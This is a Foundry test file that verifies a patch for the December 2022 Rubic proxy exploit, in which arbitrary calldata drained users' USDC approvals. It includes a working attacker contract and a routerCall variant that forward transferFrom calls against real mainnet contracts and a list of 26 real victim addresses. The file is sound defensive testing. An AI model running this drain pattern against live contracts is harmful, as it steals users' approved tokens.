// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Rubic (Dec 2022) arbitrary-call / approval drain.
//
// The fix (patch/fix.diff): both RubicProxy versions keep a manager-set allowlist of
// (router, function selector) pairs, and routerCall() / routerCallNative() forward `_data`
// only when its first four bytes are an allowed function of `_params.router`. A
// whitelisted router address alone no longer admits arbitrary calldata, so
// `USDC.transferFrom(victim, attacker, amount)` through the proxy reverts with
// RouterNotAvailable(). The patched runtimes in patch/runtime/<address>.hex are the
// patched sources (patch/src/<address>/contracts/RubicProxy.sol) compiled with the
// on-chain contracts' exact compiler settings; they are built by crypto-training's
// scripts/build-poc-patch.mjs and are the same code the EVM Playground runs in
// "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-12-Rubic_exp --match-path test/Rubic_patch.sol -vv

interface IUSDC {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
}

struct BaseCrossChainParams {
    address srcInputToken;
    uint256 srcInputAmount;
    uint256 dstChainID;
    address dstOutputToken;
    uint256 dstMinOutputAmount;
    address recipient;
    address integrator;
    address router;
}

interface IRubicProxy1 {
    function routerCall(BaseCrossChainParams calldata _params, address _gateway, bytes calldata _data)
        external
        payable;
    function routerCallNative(BaseCrossChainParams calldata _params, bytes calldata _data) external payable;
    function addAvailableRouter(address _router) external;
    function hasRole(bytes32 role, address account) external view returns (bool);
    // added by the patch
    function setAvailableRouterSelector(address _router, bytes4 _selector, bool _available) external;
    function availableRouterSelectors(address _router, bytes4 _selector) external view returns (bool);
}

interface IRubicProxy2 {
    function routerCall(
        string calldata _providerInfo,
        BaseCrossChainParams calldata _params,
        address _gateway,
        bytes calldata _data
    ) external payable;
    function routerCallNative(
        string calldata _providerInfo,
        BaseCrossChainParams calldata _params,
        bytes calldata _data
    ) external payable;
    function addAvailableRouters(address[] memory _routers) external;
    function hasRole(bytes32 role, address account) external view returns (bool);
    // added by the patch
    function setAvailableRouterSelector(address _router, bytes4 _selector, bool _available) external;
}

error RouterNotAvailable();

IUSDC constant USDC = IUSDC(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
IRubicProxy1 constant RUBIC1 = IRubicProxy1(0x3335A88bb18fD3b6824b59Af62b50CE494143333);
IRubicProxy2 constant RUBIC2 = IRubicProxy2(0x33388CF69e032C6f60A420b37E44b1F5443d3333);
address constant INTEGRATOR = 0x677d6EC74fA352D4Ef9B1886F6155384aCD70D90; // integrator used by the PoC

function victimList() pure returns (address[26] memory) {
    return [
        0x6b8D6E89590E41Fa7484691fA372c3552E93e91b,
        0x036B5805F9175297Ec2adE91678d6ea0a1e2272A,
        0xED9c18C5311DBB2b757B6913fB3FE6aa22b1A5b0,
        0xff266f62a0152F39FCf123B7086012cEb292516A,
        0x90d9b9CC1BFB77d96f9a44731159DdbcA824C63D,
        0x1dAeB36442d0B0B28e5c018078b672CF9ee9753B,
        0xF2E3628f7A85f03F0800712DF3c2EBc5BDb33981,
        0xf3f4470d71b94CD74435e2e0f0dE0DaD11eC7C5a,
        0x915E88322EDFa596d29BdF163b5197c53cDB1A68,
        0xD6aD4bcbb33215C4b63DeDa55de599d0d56BCdf5,
        0x2afeF7d7de9E1a991c385a78Fb6c950AA3487dbA,
        0x21FeBbFf2da0F3195b61eC0cA1B38Aa1f7105cDb,
        0xDbDDb2D6F3d387c0dDA16E197cd1E490543354e1,
        0x58709C660B2d908098FE95758C8a872a3CaA6635,
        0xD2C919D3bf4557419CbB519b1Bc272b510BC59D9,
        0xfE243903c13B53A57376D27CA91360C6E6b3FfAC,
        0xd5BD9464eB1A73Cca1970655708AE4F560Efc6D1,
        0xd6389E37f7c2dB6De56b92f430735D08d702111E,
        0x9f3119BEe3766b2CD25BF3808a8646A7F22ccDDC,
        0x8a4295b205DD78Bf3948D2D38a08BaAD4D28CB37,
        0xf4BA068f3F79aCBf148b43ae8F1db31F04E53861,
        0x48327499E4D71ED983DC7E024DdEd4EBB19BDb28,
        0x192FcF067D36a8BC9322b96Bb66866c52C43B43F,
        0x82Bdfc6aBe9d1dfA205f33869e1eADb729590805,
        0x44a59A1d38718c5cA8cB6E8AA7956859D947344B,
        0xD0245a08f5f5c54A24907249651bEE39F3fE7014
    ];
}

/// The DeFiHackLabs attack from test/Rubic_exp.sol (the same steps as the Playground's
/// RubicAllowanceDrain), moved into its own contract so it can run against both versions.
contract RubicAttacker {
    function _params() internal pure returns (BaseCrossChainParams memory p) {
        p.integrator = INTEGRATOR;
        p.router = address(USDC); // USDC is in availableRouters at the fork block
    }

    function _amount(address victim, address proxy) internal view returns (uint256 amount) {
        uint256 bal = USDC.balanceOf(victim);
        uint256 allow = USDC.allowance(victim, proxy);
        amount = bal >= allow ? allow : bal;
    }

    function _data(address victim, uint256 amount) internal view returns (bytes memory) {
        return abi.encodeWithSignature("transferFrom(address,address,uint256)", victim, address(this), amount);
    }

    function runV1() public {
        address[26] memory victims = victimList();
        for (uint256 i = 0; i < 8; i++) {
            RUBIC1.routerCallNative(_params(), _data(victims[i], _amount(victims[i], address(RUBIC1))));
        }
    }

    function runV2() public {
        address[26] memory victims = victimList();
        for (uint256 i = 8; i < victims.length; i++) {
            RUBIC2.routerCallNative("", _params(), _data(victims[i], _amount(victims[i], address(RUBIC2))));
        }
    }

    /// The full PoC: victims 0-7 through v1, victims 8-25 through v2.
    function run() external {
        runV1();
        runV2();
    }
}

/// A stand-in bridge router for the functionality tests.
contract MockBridgeRouter {
    uint256 public nativeReceived;
    uint256 public tokensReceived;

    function bridgeNative(uint256) external payable {
        nativeReceived += msg.value;
    }

    /// Pulls the amount the proxy approved this router (gateway) for, like a real bridge.
    function bridgeToken(address token) external {
        uint256 amount = USDC.allowance(msg.sender, address(this));
        (bool ok,) = token.call(abi.encodeWithSignature("transferFrom(address,address,uint256)", msg.sender, address(this), amount));
        require(ok, "pull failed");
        tokensReceived += amount;
    }
}

contract RubicPatchTest is Test {
    string constant PATCHED_RUNTIME_V1 = "patch/runtime/0x3335a88bb18fd3b6824b59af62b50ce494143333.hex";
    string constant PATCHED_RUNTIME_V2 = "patch/runtime/0x33388cf69e032c6f60a420b37e44b1f5443d3333.hex";
    uint256 constant LOOT = 1_475_491_811_413; // 1,475,491.811413 USDC
    bytes32 constant MANAGER_ROLE = keccak256("MANAGER_ROLE");
    uint256 constant ROLES_SLOT = 101; // AccessControlUpgradeable._roles (after Initializable + 2 x __gap[50])

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 16_260_580);
        vm.label(address(USDC), "USDC");
        vm.label(address(RUBIC1), "RubicProxy v1");
        vm.label(address(RUBIC2), "RubicProxy v2");
    }

    function _applyPatch() internal {
        vm.etch(address(RUBIC1), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME_V1))));
        vm.etch(address(RUBIC2), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME_V2))));
    }

    function _victimsTotal() internal view returns (uint256 total) {
        address[26] memory victims = victimList();
        for (uint256 i = 0; i < victims.length; i++) {
            total += USDC.balanceOf(victims[i]);
        }
    }

    /// The fork dump has no role members; grant MANAGER_ROLE by writing _roles[role].members[who].
    function _grantManager(address proxy, address who) internal {
        bytes32 roleSlot = keccak256(abi.encode(MANAGER_ROLE, ROLES_SLOT));
        vm.store(proxy, keccak256(abi.encode(who, roleSlot)), bytes32(uint256(1)));
    }

    /// Control: the unpatched proxies hand 1,475,491.81 USDC of approvals to the attacker.
    function test_vulnerable_drainsApprovals() public {
        uint256 victimsBefore = _victimsTotal();
        RubicAttacker attacker = new RubicAttacker();
        attacker.run();
        uint256 loot = USDC.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDC", loot, 6);
        emit log_named_decimal_uint("vulnerable: victims lost", victimsBefore - _victimsTotal(), 6);
        assertEq(loot, LOOT, "attacker drains every approval");
        assertEq(victimsBefore - _victimsTotal(), LOOT, "victims lose the same amount");
    }

    /// The patched proxies: the same attack reverts on its first call and nobody loses USDC.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 victimsBefore = _victimsTotal();
        RubicAttacker attacker = new RubicAttacker();

        assertFalse(RUBIC1.availableRouterSelectors(address(USDC), bytes4(0x23b872dd)), "transferFrom not allowed");
        vm.expectRevert(RouterNotAvailable.selector);
        attacker.run();

        emit log_named_decimal_uint("patched: attacker USDC", USDC.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("patched: victims' USDC (unchanged)", _victimsTotal(), 6);
        assertEq(USDC.balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(_victimsTotal(), victimsBefore, "no victim loses USDC");
    }

    /// v2 alone (victims 8-25) is blocked as well; the full run above already reverts in v1.
    function test_patched_v2ExploitBlocked() public {
        _applyPatch();
        uint256 victimsBefore = _victimsTotal();
        RubicAttacker attacker = new RubicAttacker();
        vm.expectRevert(RouterNotAvailable.selector);
        attacker.runV2();
        assertEq(USDC.balanceOf(address(attacker)), 0, "attacker gets nothing via v2");
        assertEq(_victimsTotal(), victimsBefore, "no v2 victim loses USDC");
    }

    /// The ERC-20 entry point routerCall() has the same hole: with a zero input amount its
    /// DifferentAmountSpent check (proxy's own balance) passes while USDC moves a victim's funds.
    function _routerCallDrain() internal returns (address attacker, address victim, uint256 amount) {
        attacker = makeAddr("attacker");
        victim = victimList()[8];
        amount = USDC.balanceOf(victim);
        BaseCrossChainParams memory p;
        p.srcInputToken = address(USDC); // amount 0: nothing is pulled from the attacker
        p.integrator = INTEGRATOR;
        p.router = address(USDC);
        bytes memory data = abi.encodeWithSignature("transferFrom(address,address,uint256)", victim, attacker, amount);
        vm.prank(attacker);
        RUBIC2.routerCall("", p, address(USDC), data); // gateway = USDC, also in availableRouters
    }

    function test_vulnerable_routerCallAlsoDrains() public {
        (address attacker, address victim, uint256 amount) = _routerCallDrain();
        emit log_named_decimal_uint("vulnerable: routerCall drains victim #8", USDC.balanceOf(attacker), 6);
        assertEq(USDC.balanceOf(attacker), amount, "routerCall forwards transferFrom too");
        assertEq(USDC.balanceOf(victim), 0, "victim #8 drained");
    }

    function test_patched_routerCallBlocked() public {
        _applyPatch();
        address victim = victimList()[8];
        uint256 before = USDC.balanceOf(victim);
        vm.expectRevert(RouterNotAvailable.selector);
        this.routerCallDrainExternal();
        assertEq(USDC.balanceOf(victim), before, "victim #8 keeps its USDC");
    }

    function routerCallDrainExternal() external {
        _routerCallDrain();
    }

    /// The patch keeps bridging working: a manager enables a router function, users call it.
    function test_patched_allowedRouterCallsStillWork() public {
        _applyPatch();
        address manager = makeAddr("manager");
        _grantManager(address(RUBIC1), manager);
        _grantManager(address(RUBIC2), manager);
        assertTrue(RUBIC1.hasRole(MANAGER_ROLE, manager), "manager role set (v1)");
        assertTrue(RUBIC2.hasRole(MANAGER_ROLE, manager), "manager role set (v2)");

        MockBridgeRouter router = new MockBridgeRouter();
        address[] memory routers = new address[](1);
        routers[0] = address(router);
        vm.startPrank(manager);
        RUBIC1.addAvailableRouter(address(router));
        RUBIC1.setAvailableRouterSelector(address(router), MockBridgeRouter.bridgeNative.selector, true);
        RUBIC2.addAvailableRouters(routers);
        RUBIC2.setAvailableRouterSelector(address(router), MockBridgeRouter.bridgeToken.selector, true);
        vm.stopPrank();

        BaseCrossChainParams memory p;
        p.integrator = INTEGRATOR;
        p.router = address(router);

        // 1. Native bridge through v1: the router gets msg.value minus the integrator's 0.3% fee.
        address user = makeAddr("user");
        vm.deal(user, 1 ether);
        vm.prank(user);
        RUBIC1.routerCallNative{value: 1 ether}(p, abi.encodeCall(MockBridgeRouter.bridgeNative, (56)));
        assertEq(router.nativeReceived(), 0.997 ether, "native bridge forwarded (1 ETH - 0.3% fee)");

        // A function of the same whitelisted router that was not enabled is refused.
        vm.prank(user);
        vm.expectRevert(RouterNotAvailable.selector);
        RUBIC1.routerCallNative(p, abi.encodeCall(MockBridgeRouter.bridgeToken, (address(USDC))));

        // 2. ERC-20 bridge through v2: victim #25, who approved v2, bridges 1,000 USDC honestly.
        address holder = 0xD0245a08f5f5c54A24907249651bEE39F3fE7014;
        uint256 holderBefore = USDC.balanceOf(holder);
        p.srcInputToken = address(USDC);
        p.srcInputAmount = 1_000e6;
        vm.prank(holder);
        RUBIC2.routerCall("", p, address(router), abi.encodeCall(MockBridgeRouter.bridgeToken, (address(USDC))));
        assertEq(router.tokensReceived(), 997e6, "router received 1,000 USDC - 0.3% fee");
        assertEq(holderBefore - USDC.balanceOf(holder), 1_000e6, "user paid exactly 1,000 USDC");
        assertEq(USDC.allowance(address(RUBIC2), address(router)), 0, "gateway allowance reset");
        emit log_named_decimal_uint("patched: honest native bridge (ETH)", router.nativeReceived(), 18);
        emit log_named_decimal_uint("patched: honest USDC bridge", router.tokensReceived(), 6);
    }
}
